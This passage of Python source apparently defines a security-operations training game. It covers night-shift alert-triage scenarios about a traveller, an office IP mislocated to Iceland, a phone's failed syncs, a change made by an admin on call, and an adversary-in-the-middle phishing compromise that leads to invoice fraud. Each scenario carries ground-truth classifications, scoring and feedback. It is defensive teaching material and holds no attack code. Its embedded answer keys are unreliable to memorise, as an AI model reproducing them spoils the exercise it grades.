    w.signin(D11 + timedelta(hours=2, minutes=23, seconds=41), "tom.bryce", "Exchange ActiveSync", TOM_PHONE_IP,
             "Amsterdam", "NL", result=50126, device=("(unregistered)", ""), tag="tom_noise")


def story_owen(w):
    """Owen, the IT admin on call, does an approved change from home at night."""
    w.signin(D11 + timedelta(hours=3, minutes=41, seconds=20), "owen.pryce", "Exchange admin center",
             w.home_ip["owen.pryce"], "Manchester", "GB", tag="owen_signin")
    w.audit(D11 + timedelta(hours=3, minutes=47, seconds=5), "owen.pryce", "Add-MailboxPermission",
            w.home_ip["owen.pryce"], "Grant FullAccess on shared mailbox nightdesk@ to ellie.ward", tag="owen_grant")


def story_nadia(w):
    """Nadia comes in early on the 11th; her first sign-in on the new office line."""
    at = lambda h, m, s: D11 + timedelta(hours=h, minutes=m, seconds=s)
    w.office_signin(at(3, 55, 10), "ellie.ward", "Outlook", tag="newip_n2")
    w.office_signin(at(4, 12, 33), "dev.chauhan", "Warehouse Portal", device=w.kiosk, tag="newip_n2")
    w.office_signin(at(4, 30, 55), "nadia.ferreira", "Outlook", tag="nadia_alert")


# --- Incidents -----------------------------------------------------------------------------

def incident_lena(ids):
    lena = upn("lena.marsh")
    return {
        "id": "ALR-10442",
        "arrives_at": "2026-12-10T02:14:37Z",
        "title": "Late-night sign-in from abroad",
        "alert": {
            "id": "ALR-10442", "rule": "Sign-in from a country not seen for this user in 30 days",
            "severity": "Medium", "time": "2026-12-10T02:14:37Z", "user": lena, "host": "LAPTOP-LM01",
            "summary": "Successful sign-in to Outlook from Lisbon, Portugal (PT). This user's sign-ins in the "
                       "last 30 days were all from Great Britain (GB).",
            "entities": [
                {"type": "Account", "value": lena, "query": f'SigninLogs | where UserPrincipalName == "{lena}" | order by TimeGenerated desc'},
                {"type": "Host", "value": "LAPTOP-LM01", "query": 'Devices | where DeviceName == "LAPTOP-LM01"'},
                {"type": "IP", "value": LISBON_IP, "query": f'SigninLogs | where IPAddress == "{LISBON_IP}"'},
            ],
        },
        "comments": [{"author": "Priya Shah (evening shift)", "time": "2026-12-10T02:28:00Z",
                      "text": "Came in just after 02:00 and I didn't get to it before handover. My handover notes are in your mail."}],
        "sla": MEDIUM_SLA,
        "playbook": SUSPICIOUS_SIGNIN_PLAYBOOK,
        "truth": {
            "classification": "BenignPositive",
            "summary": "Lena Marsh flew to Lisbon on 9 December for a trip her manager approved (TR-2304). At 02:12 she "
                       "mistyped her password once, then signed in at 02:14 from her own company laptop and completed "
                       "MFA. The rule fired correctly, because Portugal really was a new country for her, but the "
                       "activity was legitimate. Correct outcome: Benign Positive, no containment.",
            "timeline": [
                {"time": "2026-12-09T16:02:00Z", "text": "Last sign-in from Manchester, on her own laptop."},
                {"time": "2026-12-09 (evening)", "text": "Flies to Lisbon; travel approved in TR-2304."},
                {"time": "2026-12-10T02:12:05Z", "text": "One failed sign-in from Lisbon: wrong password."},
                {"time": "2026-12-10T02:14:37Z", "text": "Successful sign-in with MFA from the same laptop. Alert fires."},
                {"time": "2026-12-10T02:19:50Z", "text": "Opens the Warehouse Portal from the same laptop."}],
            "techniques": [],
        },
        "checkpoints": [
            {"id": "cp_alert", "task": "Find the sign-in that triggered the alert",
             "finding": "The alerting sign-in: Outlook from Lisbon on LAPTOP-LM01, MFA completed",
             "row_ids": ids["lena_alert"], "why": "Always start from the raw event behind the alert, not the alert's summary.",
             "how": f'SigninLogs | where UserPrincipalName == "{lena}" and Country == "PT"'},
            {"id": "cp_history", "task": "Review the user's sign-in history before the alert",
             "finding": "Her earlier sign-ins were from Manchester on the same laptop", "row_ids": ids["lena_gb"],
             "why": "Last UK sign-in at 16:02, roughly ten hours before the alert: enough time for a flight, so there is no impossible travel.",
             "how": f'SigninLogs | where UserPrincipalName == "{lena}" | order by TimeGenerated desc'},
            {"id": "cp_failed", "task": "Explain the failed sign-in just before the alert",
             "finding": "The failed attempt at 02:12 was a single wrong password", "row_ids": ids["lena_typo"],
             "why": "One failure followed by a success on the same device looks like a typo, not password guessing, which shows many failures.",
             "how": f'SigninLogs | where UserPrincipalName == "{lena}" and ResultType != 0'},
            {"id": "cp_device", "task": "Verify the device used for the sign-in",
             "finding": "The Lisbon sign-in came from Lena's own registered, compliant laptop", "row_ids": ids["lena_device"],
             "why": "Same DeviceId as her enrolled laptop in the Devices table. A stolen password alone does not give an attacker her managed device.",
             "how": 'Devices | where DeviceName == "LAPTOP-LM01"'},
            {"id": "cp_reason", "task": "Look for a business reason for the location",
             "finding": "Lena has approved travel to Lisbon for these dates",
             "row_ids": ids["lena_travel"] + ["m-01"] + ids["lena_autoreply"],
             "why": "TR-2304 places her in Lisbon from 9 to 12 December, approved by her manager; an all-staff email and her own out-of-office say the same.",
             "how": 'TravelRequests | where Employee contains "lena"',
             "how_alt": "Or: the all-staff email from Ravi Menon in Mail, or her out-of-office setting in the mailbox audit log."},
        ],
        "decoys": [
            {"label": "Tom Bryce's failed sign-ins from Amsterdam", "row_ids": ids["tom_noise"],
             "why": "Known noise from the handover (INC-5521), unrelated to Lena's alert."},
            {"label": "Jon Hale's non-compliant laptop", "row_ids": ids["jon_device"],
             "why": "A real hygiene issue, but nothing to do with this alert."},
            {"label": "The IT ticket about Tom's phone (INC-5521)", "row_ids": ["m-05"],
             "why": "Explains known noise for a different user; not evidence about Lena."},
        ],
        "responses": {
            "required": [],
            "recommended": [],
            "none_needed": True,
            "harmful": {
                "reset_password": "Forces a travelling colleague to reset her password mid-trip for legitimate activity.",
                "revoke_sessions": "Signs Lena out of everything abroad for legitimate activity.",
                "disable_account": "Locks a Key Account Manager out during a customer expo, for approved travel.",
                "isolate_host": "Cuts her laptop off the network although nothing on it is suspicious.",
                "escalate": "Pages the shift lead at 3 am for approved business travel.",
            },
        },
        "feedback": {
            "TruePositive": "Nothing here points to compromise: own managed laptop, approved travel, MFA completed, and a believable gap since the last UK sign-in.",
            "BenignPositive": "The activity really happened and the rule matched it, but it was legitimate business travel.",
            "FalsePositive": "False Positive is for when the rule fires on activity that did not happen or does not match the rule. Here the sign-in really came from a new country, so the rule worked; the activity was simply legitimate: Benign Positive.",
        },
        "lead_reactions": [
            {"when": {"picked": "disable_account"},
             "text": "Lena just messaged my personal phone from Lisbon: her account's disabled and she's presenting in five hours. Was that necessary? Re-enabling it."},
            {"when": {"picked_any": ["reset_password", "revoke_sessions"]},
             "text": "Lena's been kicked out of everything mid-trip. Her travel was approved; next time check that before resetting."},
            {"when": {"picked": "escalate"},
             "text": "You paged me at 3 am for approved business travel? It's fine, but check travel and devices before you call."},
            {"when": {"correct": False},
             "text": "You closed Lena's alert as {chosen}? Her trip was approved and it was her own laptop. Worth a second look in the morning."},
            {"when": {}, "text": "Saw ALR-10442 closed as legitimate travel. Nice and tidy."},
        ],
        "carry": [
            {"when": {"picked_any": CONTAINMENT}, "set": "lena_locked_out",
             "note": "Lena was locked out of her account during the expo. Her manager will have questions."},
        ],
    }


def incident_new_line(ids):
    dev, ellie = upn("dev.chauhan"), upn("ellie.ward")
    return {
        "id": "ALR-10443",
        "arrives_at": "2026-12-10T03:19:40Z",
        "title": "Night sign-in from Iceland",
        "alert": {
            "id": "ALR-10443", "rule": "Sign-in from a country not seen for this user in 30 days",
            "severity": "Medium", "time": "2026-12-10T03:19:40Z", "user": dev, "host": "KIOSK-WH01",
            "summary": "Successful sign-in to Warehouse Portal from Reykjavik, Iceland (IS). This user's sign-ins in the "
                       "last 30 days were all from Great Britain (GB). A similar alert for ellie.ward was grouped "
                       "into this incident.",
            "entities": [
                {"type": "Account", "value": dev, "query": f'SigninLogs | where UserPrincipalName == "{dev}" | order by TimeGenerated desc'},
                {"type": "Account", "value": ellie, "query": f'SigninLogs | where UserPrincipalName == "{ellie}" | order by TimeGenerated desc'},
                {"type": "Host", "value": "KIOSK-WH01", "query": 'Devices | where DeviceName == "KIOSK-WH01"'},
                {"type": "IP", "value": NEW_OFFICE_IP, "query": f'SigninLogs | where IPAddress == "{NEW_OFFICE_IP}"'},
            ],
        },
        "comments": [],
        "sla": MEDIUM_SLA,
        "playbook": SUSPICIOUS_SIGNIN_PLAYBOOK,
        "truth": {
            "classification": "FalsePositive",
            "summary": f"At 03:00 IT moved the Manchester office to a new internet line (CHG-2196). The location database "
                       f"still places the new address, {NEW_OFFICE_IP}, in Reykjavik, Iceland. Dev never left the "
                       f"warehouse: he signed in from the office at 02:47 and again from the same kiosk at 03:16, and "
                       f"Ellie appears on the same address two minutes later. The alert describes a sign-in from Iceland "
                       f"that never happened, because the location data was wrong. Correct outcome: False Positive, no "
                       f"containment; ask for the rule to be tuned so the new office address counts as a known location.",
            "timeline": [
                {"time": "2026-12-09T15:10:00Z", "text": "IT announces the move to a new internet line (CHG-2196)."},
                {"time": "2026-12-10T02:47:12Z", "text": "Dev signs in on the warehouse kiosk from the old office address, in Manchester."},
                {"time": "2026-12-10T03:00:00Z", "text": "The office switches lines; connections drop for about 15 minutes."},
                {"time": "2026-12-10T03:16:40Z", "text": f"Dev signs in again on the same kiosk, now from {NEW_OFFICE_IP}, which the location database places in Iceland."},
                {"time": "2026-12-10T03:18:05Z", "text": "Ellie signs in from the same address."},
                {"time": "2026-12-10T03:19:40Z", "text": "Alert fires, with Ellie's matching alert grouped in."}],
            "techniques": [],
        },
        "checkpoints": [
            {"id": "cp_alert", "task": "Find the sign-in that triggered the alert",
             "finding": f"Dev's sign-in on the warehouse kiosk at 03:16 from {NEW_OFFICE_IP}, placed in Reykjavik",
             "row_ids": ids["dev_alert"], "why": "Start from the raw event: the user, the device and the address behind the alert.",
             "how": f'SigninLogs | where UserPrincipalName == "{dev}" and Country == "IS"'},
            {"id": "cp_before", "task": "Check where the user was just before",
             "finding": "Half an hour earlier, Dev signed in from the office in Manchester on the same kiosk",
             "row_ids": ids["dev_before"],
             "why": "Manchester at 02:47 and Iceland at 03:16, on a kiosk that stays in the warehouse: nobody travels that fast. Something is wrong with the location, not with Dev.",
             "how": f'SigninLogs | where UserPrincipalName == "{dev}" | order by TimeGenerated desc'},
            {"id": "cp_scope", "task": "Check who else is using that address",
             "finding": "Ellie signed in from the same address two minutes later, after signing in from the office before it",
             "row_ids": ids["ellie_same_ip"] + ids["newip_n1"],
             "why": "Two night-shift staff 'in Iceland' at the same moment, both on office devices: the address belongs to the office.",
             "how": f'SigninLogs | where IPAddress == "{NEW_OFFICE_IP}"'},
            {"id": "cp_change", "task": "Find out why the office's address changed",
             "finding": f"IT moved the office to a new internet line at 03:00 (CHG-2196): new address {NEW_OFFICE_IP}",
             "row_ids": ids["chg_2196"] + ["m-08"],
             "why": "The new address is so new that the location database still places it in Iceland. The rule trusted that wrong location.",
             "how": 'ChangeRequests | where Title contains "internet"',
             "how_alt": "Or: the IT Service Desk's network change notice in Mail."},
        ],
        "decoys": [
            {"label": "Lena Marsh's sign-ins from Lisbon", "row_ids": ids["lena_alert"] + ids["lena_typo"] + ids["lena_portal"],
             "why": "A different user and a different alert (ALR-10442)."},
            {"label": "Tom Bryce's failed sign-ins from Amsterdam", "row_ids": ids["tom_noise"],
             "why": "Known noise (INC-5521), unrelated to the warehouse."},
        ],
        "responses": {
            "required": [],
            "recommended": ["tune_rule"],
            "none_needed": True,
            "harmful": {
                "reset_password": "Dev did nothing wrong; a reset at 3 am locks the warehouse supervisor out.",
                "revoke_sessions": "Signs the night warehouse staff out for a location glitch.",
                "disable_account": "Locks the night warehouse supervisor out before the 4 am trucks arrive.",
                "isolate_host": "Cuts the warehouse kiosk off the network for a location glitch.",
                "escalate": "Pages the shift lead at 3 am for a location database problem.",
            },
            "why": {
                "tune_rule": "Until the new office address is a known location, the rule fires for everyone who signs in at the office.",
            },
        },
        "feedback": {
            "TruePositive": "Nothing malicious happened: two warehouse staff on office devices, a planned network change, and a location database that's out of date.",
            "BenignPositive": "Benign Positive would mean Dev really signed in from Iceland and it was fine. He didn't: the location was wrong, so the rule fired on something that never happened. That's a False Positive.",
            "FalsePositive": "The location data was wrong, so the alert described a sign-in that never happened.",
        },
        "lead_reactions": [
            {"when": {"picked_any": CONTAINMENT},
             "text": "Dev's just rung me: he's locked out of the warehouse kiosk and the 4 am trucks are waiting. For a location glitch? Undoing it."},
            {"when": {"chosen": "TruePositive"},
             "text": "A True Positive? Dev was standing in the warehouse. That address is our new internet line; the location database is wrong."},
            {"when": {"chosen": "BenignPositive"},
             "text": "Close, but Dev never went to Iceland. The location was wrong, so the rule fired on something that didn't happen: that's a False Positive."},
            {"when": {"picked": "tune_rule"},
             "text": "Good catch on the new office line, and thanks for asking detection engineering to tune the rule. That'll save the day shift a pile of alerts."},
            {"when": {},
             "text": "Right call on the Iceland alert. Next time, ask for the rule to be tuned too, or it'll keep firing for everyone in the office."},
        ],
        "carry": [
            {"when": {"picked": "tune_rule"}, "set": "geo_rule_tuned", "clear": ["geo_rule_untuned"],
             "note": "You asked detection engineering to tune the 'new country' rule for the office's new address."},
            {"when": {"not_picked": "tune_rule"}, "set": "geo_rule_untuned",
             "note": "Nobody asked for the 'new country' rule to be tuned: it still thinks the office is in Iceland."},
            {"when": {"picked_any": CONTAINMENT}, "set": "dev_locked_out",
             "note": "Dev was locked out of the warehouse kiosk while the 4 am trucks waited."},
        ],
    }


def incident_tom(ids, tables):
    tom = upn("tom.bryce")
    alert_time = "2026-12-11T02:24:10Z"
    times = {r["_id"]: r["TimeGenerated"] for r in tables["SigninLogs"]}
    failures = [i for i in ids["tom_noise"] if times[i] <= alert_time]
    recent = [i for i in failures if times[i] >= "2026-12-10T23:24:10Z"]
    normal = [i for i in ids["tom_normal"] if times[i] <= alert_time]
    return {
        "id": "ALR-10469",
        "arrives_at": alert_time,
        "title": "Failed sign-ins for the fleet coordinator",
        "alert": {
            "id": "ALR-10469", "rule": "Multiple failed sign-ins for one user",
            "severity": "Low", "time": alert_time, "user": tom, "host": "-",
            "summary": f"{len(recent)} failed sign-ins for {tom} in the last 3 hours from {TOM_PHONE_IP} "
                       "(Amsterdam, NL) via Exchange ActiveSync.",
            "entities": [
                {"type": "Account", "value": tom, "query": f'SigninLogs | where UserPrincipalName == "{tom}" | order by TimeGenerated desc'},
                {"type": "IP", "value": TOM_PHONE_IP, "query": f'SigninLogs | where IPAddress == "{TOM_PHONE_IP}"'},
            ],
        },
        "comments": [{"author": "Priya Shah (evening shift)", "time": "2026-12-11T02:27:00Z",
                      "text": "Came in just before handover, didn't get to it."}],
        "sla": LOW_SLA,
        "playbook": SUSPICIOUS_SIGNIN_PLAYBOOK,
        "truth": {
            "classification": "BenignPositive",
            "summary": f"Tom Bryce's old phone is still trying to sync his mail with an expired password through his VPN "
                       f"app's exit node in Amsterdam ({TOM_PHONE_IP}), every half hour, as it has since Wednesday night. "
                       f"IT tracks it as INC-5521. None of those attempts succeeded, and Tom's real sign-ins on his own "
                       f"laptop work normally. The rule fired correctly on failures that really happened, but they are "
                       f"harmless: Benign Positive, no action.",
            "timeline": [
                {"time": "2026-12-09T21:40:00Z", "text": "IT opens INC-5521 for Tom's old phone."},
                {"time": "2026-12-09T22:03:00Z", "text": "The phone starts failing every half hour from Amsterdam."},
                {"time": alert_time, "text": "Enough failures in three hours for the alert to fire."}],
            "techniques": [],
        },
        "checkpoints": [
            {"id": "cp_failures", "task": "Look at the failed sign-ins behind the alert",
             "finding": "An unregistered device failing every half hour with a wrong password, always from the same Amsterdam address over Exchange ActiveSync",
             "row_ids": failures,
             "why": "A steady, machine-like rhythm from one device looks like a misconfigured app, not a person guessing passwords.",
             "how": f'SigninLogs | where UserPrincipalName == "{tom}" and ResultType != 0'},
            {"id": "cp_known", "task": "Check whether this is already known",
             "finding": "IT already tracks it as INC-5521: Tom's old phone retrying an expired password",
             "row_ids": ["m-05"],
             "why": "Known issues are why handovers and tickets exist: check them before you start from scratch.",
             "how_mail": "Mail: 'INC-5521: repeated sign-in failures for tom.bryce' from the IT Service Desk, or Priya's handover."},
            {"id": "cp_normal", "task": "Check Tom's own sign-ins",
             "finding": "Tom's real sign-ins, on his own laptop from the office or home, succeed as usual",
             "row_ids": normal,
             "why": "His account works normally from his own device; only the old phone fails, and none of its attempts got in.",
             "how": f'SigninLogs | where UserPrincipalName == "{tom}" and ResultType == 0'},
        ],
        "decoys": [
            {"label": "Lena Marsh's single typo on Thursday", "row_ids": ids["lena_typo"],
             "why": "Another user's one-off failed sign-in, unrelated."},
            {"label": "Jon Hale's non-compliant laptop", "row_ids": ids["jon_device"],
             "why": "Nothing to do with Tom's phone."},
        ],
        "responses": {
            "required": [],
            "recommended": [],
            "none_needed": True,
            "harmful": {
                "reset_password": "Tom's password isn't the problem: the old phone has an expired one stored.",
                "revoke_sessions": "Signs Tom out of everything for a phone issue IT already tracks.",
                "disable_account": "Locks the fleet coordinator out for a known phone issue.",
                "isolate_host": "Tom's laptop isn't involved.",
                "escalate": "Known noise, tracked in INC-5521: no need to page the shift lead.",
            },
        },
        "feedback": {
            "TruePositive": "Not an attack: the same old phone, the same expired password, the same Amsterdam VPN exit, and IT already tracks it.",
            "BenignPositive": "The failures really happened and match the rule, but they're harmless: Tom's old phone.",
            "FalsePositive": "The failures really happened, so the rule worked. Real but harmless activity is Benign Positive.",
        },
        "lead_reactions": [
            {"when": {"picked_any": CONTAINMENT + ["isolate_host"]},
             "text": "You locked Tom out over his old phone? That's INC-5521, it's in the handover. Undoing it."},
            {"when": {"picked": "escalate"},
             "text": "You paged me for Tom's phone? It's in Priya's handover and in INC-5521."},
            {"when": {"chosen": "TruePositive"},
             "text": "Tom's phone isn't an attack: same Amsterdam address, same expired password, tracked in INC-5521."},
            {"when": {"chosen": "FalsePositive"},
             "text": "Tom's failures really happened, they're just harmless: that's Benign Positive, not False Positive."},
            {"when": {}, "text": "Tom's phone again. Quick close, good: that's how you keep a queue moving."},
        ],
        "carry": [],
    }


def incident_aisha(ids):
    aisha = upn("aisha.karim")
    return {
        "id": "ALR-10471",
        "arrives_at": "2026-12-11T03:08:12Z",
        "title": "Inbox rule after an unfamiliar sign-in",
        "alert": {
            "id": "ALR-10471", "rule": "Suspicious inbox rule created after a sign-in from an unfamiliar IP",
            "severity": "High", "time": "2026-12-11T03:08:12Z", "user": aisha, "host": "-",
            "summary": f"A new inbox rule was created for {aisha} minutes after a sign-in from {ATTACKER_IP} "
                       "(Frankfurt, DE). The rule moves messages and marks them as read.",
            "entities": [
                {"type": "Account", "value": aisha, "query": f'SigninLogs | where UserPrincipalName == "{aisha}" | order by TimeGenerated desc'},
                {"type": "IP", "value": ATTACKER_IP, "query": f'SigninLogs | where IPAddress == "{ATTACKER_IP}"'},
                {"type": "Inbox rule", "value": "..", "query": f'MailboxAuditLogs | where UserId == "{aisha}"'},
            ],
        },
        "comments": [],
        "sla": HIGH_SLA,
        "playbook": {"name": "Phishing and mailbox compromise triage", "steps": [
            {"id": "pb1", "text": "Find out how the attacker could have got in."},
            {"id": "pb2", "text": "Work out who received the lure and who acted on it."},
            {"id": "pb3", "text": "Check the sign-ins that followed, and from where."},
            {"id": "pb4", "text": "Look for mailbox changes: rules, forwarding, delegates."},
            {"id": "pb5", "text": "Find out what the attacker did with the access."},
            {"id": "pb6", "text": "Contain the account and protect other users."}]},
        "truth": {
            "classification": "TruePositive",
            "summary": f"A phishing email posing as a supplier invoice reached Aisha, Mei and Sam at 17:31. Aisha opened the "
                       f"link at 17:46 and logged in on a fake page that relayed her login to the real service, so the "
                       f"attacker's server at {ATTACKER_IP} signed in as her (she approved the MFA prompt herself) and "
                       f"captured her session. The evening shift closed that sign-in alert as a probable VPN. At 02:51 the "
                       f"attacker reused the stolen session token, created an inbox rule hiding mail about invoices, "
                       f"payments and banks, and at 03:04 emailed Mei from Aisha's account asking her to change the "
                       f"supplier's bank details before the morning's payment run. Sam's click was blocked. Correct "
                       f"outcome: True Positive; reset the password AND revoke sessions (a reset alone leaves the stolen "
                       f"token working), remove the rule, block the sender, warn Mei, and escalate.",
            "timeline": [
                {"time": "2026-12-10T17:31:08Z", "text": "Phishing email posing as Northgate Freight reaches three people."},
                {"time": "2026-12-10T17:46:51Z", "text": "Aisha opens the link."},
                {"time": "2026-12-10T17:47:30Z", "text": "Sign-in as Aisha from the attacker's server in Frankfurt, MFA approved by her."},
                {"time": "2026-12-10T18:02:10Z", "text": "Sam's click on the same link is blocked."},
                {"time": "2026-12-11T02:51:19Z", "text": "Attacker reuses the stolen session: no password or MFA needed."},
                {"time": "2026-12-11T02:58:40Z", "text": "Inbox rule hides mail about invoices, payments and banks."},
                {"time": "2026-12-11T03:04:12Z", "text": "Fraudulent 'updated bank details' email from Aisha's account to Mei."},
                {"time": "2026-12-11T03:08:12Z", "text": "Alert fires."}],
            "techniques": [
                {"id": "T1566.002", "name": "Phishing: Spearphishing Link"},
                {"id": "T1557", "name": "Adversary-in-the-Middle"},
                {"id": "T1550.004", "name": "Use Alternate Authentication Material: Web Session Cookie"},
                {"id": "T1564.008", "name": "Hide Artifacts: Email Hiding Rules"},
                {"id": "T1534", "name": "Internal Spearphishing"},
            ],
        },
        "checkpoints": [
            {"id": "cp_email", "task": "Identify the phishing email Aisha received",
             "finding": "A fake Northgate Freight invoice from a look-alike domain, with one link",
             "row_ids": ids["phish_aisha"] + ["m-09"],
             "why": "northgate-freight-invoices.example is not the supplier's real domain (northgatefreight.example).",
             "how": f'EmailEvents | where RecipientAddress == "{aisha}" | order by TimeGenerated desc',
             "how_alt": "Or: Sam Okoro's report of the same email in Mail."},
            {"id": "cp_click", "task": "Confirm whether Aisha opened the link",
             "finding": "Aisha's click on the phishing link was allowed at 17:46", "row_ids": ids["aisha_click"],
             "why": "An allowed click on a credential-phishing link is the moment the account was put at risk.",
             "how": f'UrlClickEvents | where AccountUpn == "{aisha}"'},
            {"id": "cp_aitm", "task": "Find the sign-in that followed the click",
             "finding": "40 seconds later, a sign-in as Aisha from Frankfurt with MFA completed", "row_ids": ids["aitm_signin"],
             "why": "A fake page relayed her login, so the attacker's server signed in and Aisha approved MFA herself. MFA did not stop it.",
             "how": f'SigninLogs | where UserPrincipalName == "{aisha}" and Country == "DE"'},
            {"id": "cp_replay", "task": "Find the attacker's sign-ins tonight",
             "finding": "Sign-ins at 02:51 and 03:03 satisfied by a token claim: a stolen session being reused",
             "row_ids": ids["token_replay"],
             "why": "'MFA requirement satisfied by claim in the token' with no password means a session token is being replayed; a password reset alone won't stop it.",
             "how": f'SigninLogs | where IPAddress == "{ATTACKER_IP}"'},
            {"id": "cp_rule", "task": "Find the mailbox change behind the alert",
             "finding": "An inbox rule named '..' hiding mail about invoices, payments and banks", "row_ids": ids["evil_rule"],
             "why": "Hiding replies about payments keeps the victim from noticing the fraud.",
             "how": f'MailboxAuditLogs | where UserId == "{aisha}"'},
            {"id": "cp_bec", "task": "Find out what the attacker did with the access",
             "finding": "An email from Aisha's account asking Mei to change the supplier's bank details",
             "row_ids": ids["bec_email"],
             "why": "This is the goal: redirect a real supplier payment to the attacker. Mei must be warned before she acts on it.",
             "how": f'EmailEvents | where SenderAddress == "{aisha}"'},
            {"id": "cp_scope", "task": "Check who else received the lure",
             "finding": "Mei and Sam got the same email; Sam's click was blocked", "row_ids": ids["phish_others"] + ids["sam_blocked"],
             "why": "Scoping tells you whether there is more than one compromised account.",
             "how": f'EmailEvents | where SenderAddress == "{PHISH_SENDER}"'},
        ],
        "decoys": [
            {"label": "The genuine Northgate Freight invoice", "row_ids": ids["real_invoice"],
             "why": "Sent from the supplier's real domain; it's what the phishing email imitated."},
            {"label": "Clara Voss's newsletter rule", "row_ids": ids["clara_rule"],
             "why": "An ordinary inbox rule created from the office; not every rule is malicious."},
            {"label": "Lena Marsh's out-of-office", "row_ids": ids["lena_autoreply"],
             "why": "A normal mailbox setting change, unrelated to this incident."},
            {"label": "Tom Bryce's failed sign-ins from Amsterdam", "row_ids": ids["tom_noise"],
             "why": "Known noise (INC-5521), unrelated to Aisha."},
        ],
        "responses": {
            "required": ["reset_password", "revoke_sessions", "remove_rule"],
            "recommended": ["block_sender", "notify_users", "escalate"],
            "harmful": {
                "isolate_host": "Aisha's laptop wasn't involved: the attacker used a stolen session from their own server. Isolating it doesn't remove them.",
            },
            "why": {
                "reset_password": "The attacker knows her password.",
                "revoke_sessions": "A stolen session token keeps working after a password reset until it is revoked.",
                "remove_rule": "Otherwise replies about the fraudulent payment stay hidden from Aisha.",
                "block_sender": "Stops more lures from the look-alike domain.",
                "notify_users": "Mei has a fraudulent bank-details request in her inbox.",
                "escalate": "Active payment fraud on a Finance account warrants the shift lead.",
            },
        },
        "feedback": {
            "TruePositive": "A real compromise with an attacker active tonight.",
            "BenignPositive": "Not benign: the rule was created from attacker infrastructure using a stolen session, and a fraudulent payment request followed.",
            "FalsePositive": "The rule fired on activity that really happened, and that activity was malicious: True Positive.",
        },
        "lead_reactions": [
            {"when": {"correct": False},
             "text": "{chosen}?! That rule came from a Frankfurt IP using a stolen session. I'm reopening it and containing now, but the attacker's had the night."},
            {"when": {"missed": "revoke_sessions"},
             "text": "Password's reset, but Aisha's sessions are still live: the attacker's token still works. I'm revoking them now, but they've had another hour in her mailbox."},
            {"when": {"missed": "remove_rule"},
             "text": "The inbox rule is still there, hiding replies about the payment. Removing it now."},
            {"when": {"missed": "reset_password"},
             "text": "Some containment steps are missing on Aisha's account. I'll finish them."},
            {"when": {"picked": "notify_users"},
             "text": "Good containment on Aisha, and thanks for warning Mei: she was about to change Northgate's bank details before the 10:00 payment run."},
            {"when": {},
             "text": "Good containment on Aisha. Did anyone warn Mei about that bank-details email? The payment run is at 10:00."},
        ],
        "carry": [
            {"when": {"correct": False}, "set": "aisha_compromise_missed",
             "note": "Aisha's compromise was closed as harmless; the attacker kept her session for the rest of the night."},
            {"when": {"correct": True, "missed": "revoke_sessions"}, "set": "aisha_token_live",
             "note": "Aisha's sessions weren't revoked: the attacker's stolen token kept working for another hour."},
            {"when": {"correct": True, "missed": "remove_rule"}, "set": "aisha_rule_live",
             "note": "The hidden inbox rule stayed on Aisha's mailbox overnight."},
            {"when": {"picked": "notify_users"}, "set": "mei_warned",
             "note": "Mei was warned about the fake bank-details email before the payment run."},
            {"when": {"not_picked": "notify_users"}, "set": "mei_not_warned",
             "note": "Nobody warned Mei about the fake bank-details email, and the payment run is at 10:00."},
        ],
    }


def incident_owen(ids):
    owen, ellie = upn("owen.pryce"), upn("ellie.ward")
    return {
        "id": "ALR-10473",
        "arrives_at": "2026-12-11T03:47:35Z",
        "title": "Mailbox access granted at night",
        "alert": {
            "id": "ALR-10473", "rule": "Mailbox permission granted outside business hours",
            "severity": "Low", "time": "2026-12-11T03:47:35Z", "user": owen, "host": "LAPTOP-OP04",
            "summary": f"{owen} granted FullAccess on the shared mailbox nightdesk@ to {ellie} at 03:47 UTC, "
                       "outside business hours (08:00-18:00).",
            "entities": [
                {"type": "Account", "value": owen, "query": f'SigninLogs | where UserPrincipalName == "{owen}" | order by TimeGenerated desc'},
                {"type": "Account", "value": ellie, "query": f'SigninLogs | where UserPrincipalName == "{ellie}" | order by TimeGenerated desc'},
                {"type": "Mailbox", "value": "nightdesk@", "query": 'MailboxAuditLogs | where Details contains "nightdesk"'},
            ],
        },
        "comments": [],
        "sla": LOW_SLA,
        "playbook": CHANGE_PLAYBOOK,
        "truth": {
            "classification": "BenignPositive",
            "summary": "Owen Pryce, the IT admin on call, gave Ellie Ward access to the night desk shared mailbox at 03:47, "
                       "from home, signed in on his own laptop with MFA. It was planned and approved as CHG-2207 for the "
                       "new night dispatch rota and happened inside its 03:30-04:30 window. The rule fired correctly on a "
                       "permission change at night, but the activity was legitimate: Benign Positive, no action.",
            "timeline": [
                {"time": "2026-12-11T03:30:00Z", "text": "CHG-2207's window opens."},
                {"time": "2026-12-11T03:41:20Z", "text": "Owen signs in from home on his own laptop, with MFA."},
                {"time": "2026-12-11T03:47:05Z", "text": "He grants Ellie FullAccess on nightdesk@. Alert fires 30 seconds later."}],
            "techniques": [],
        },
        "checkpoints": [
            {"id": "cp_change", "task": "Find the permission change behind the alert",
             "finding": "FullAccess on the nightdesk@ shared mailbox granted to Ellie Ward by Owen's account",
             "row_ids": ids["owen_grant"],
             "why": "Start from the raw change: who granted what to whom, and from where.",
             "how": f'MailboxAuditLogs | where UserId == "{owen}"'},
            {"id": "cp_who", "task": "Confirm who made the change",
             "finding": "Owen signed in at 03:41 from his usual home address on his own laptop, with MFA",
             "row_ids": ids["owen_signin"],
             "why": "His own enrolled laptop, his usual address and MFA: this is Owen at work, not someone using his account.",
             "how": f'SigninLogs | where UserPrincipalName == "{owen}" | order by TimeGenerated desc'},
            {"id": "cp_approved", "task": "Check whether the change was planned",
             "finding": "CHG-2207: an approved change to give night dispatch the nightdesk@ mailbox, 03:30-04:30 tonight",
             "row_ids": ids["chg_2207"],
             "why": "Admin work at odd hours is normal when it's planned, approved and inside its window.",
             "how": 'ChangeRequests | where Title contains "nightdesk"'},
        ],
        "decoys": [
            {"label": "Owen's earlier permission change for dispatch@", "row_ids": ids["owen_old_grant"],
             "why": "A different, older change from Tuesday afternoon."},
            {"label": "Clara Voss's newsletter rule", "row_ids": ids["clara_rule"],
             "why": "An ordinary inbox rule, unrelated to Owen's change."},
        ],
        "responses": {
            "required": [],
            "recommended": [],
            "none_needed": True,
            "harmful": {
                "reset_password": "Locks the on-call IT admin out in the middle of an approved change.",
                "revoke_sessions": "Kicks Owen out in the middle of an approved change.",
                "disable_account": "Disables the on-call IT admin's account for planned work.",
                "isolate_host": "Cuts Owen's laptop off for an approved change.",
                "escalate": "An approved change on the calendar doesn't need the shift lead at 4 am.",
            },
        },
        "feedback": {
            "TruePositive": "Nothing suggests misuse: the admin's own laptop and home address, MFA, and an approved change inside its window.",
            "BenignPositive": "It happened, it matched the rule, and it was planned and approved.",
